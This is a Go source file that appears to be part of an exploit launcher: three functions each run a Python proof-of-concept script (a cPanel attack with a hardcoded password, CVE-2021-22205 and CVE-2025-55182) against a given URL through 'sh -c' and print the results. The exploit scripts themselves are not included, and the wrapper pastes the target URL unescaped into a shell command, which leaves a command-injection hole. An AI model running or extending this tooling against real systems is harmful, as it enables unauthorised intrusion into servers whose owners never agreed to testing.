package main



import (


"os/exec"
"fmt"
)






func cpanel ( url string)  {


//using python by line cmd to trigger exploit in url


cmd := fmt.Sprintf("python3 pocs/cpanel.py  --target  %s  --password Atilalima@100",  url)
 
//fmt.Println(cmd)
 
c := exec.Command("sh",  "-c" ,  cmd) 
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}
  
out_str := string(out)

fmt.Println(out_str)

}




func cve_2021_22205 ( url string)  {


//using python by line cmd to trigger exploit in url


cmd := fmt.Sprintf("python3 pocs/cve_2021_22205.py  %s",  url)
 
//fmt.Println(cmd)
 
c := exec.Command("sh",  "-c" ,  cmd) 
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}
  
out_str := string(out)

fmt.Println(out_str)

}



func cve_2025_55182( url string)  {


//using python by line cmd to trigger exploit in url


cmd := fmt.Sprintf("python3 pocs/cve_2025_55182.py %s",  url)
 
//fmt.Println(cmd)

c := exec.Command("sh",  "-c" ,  cmd) 
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}
  
out_str := string(out)

fmt.Println(out_str)

}





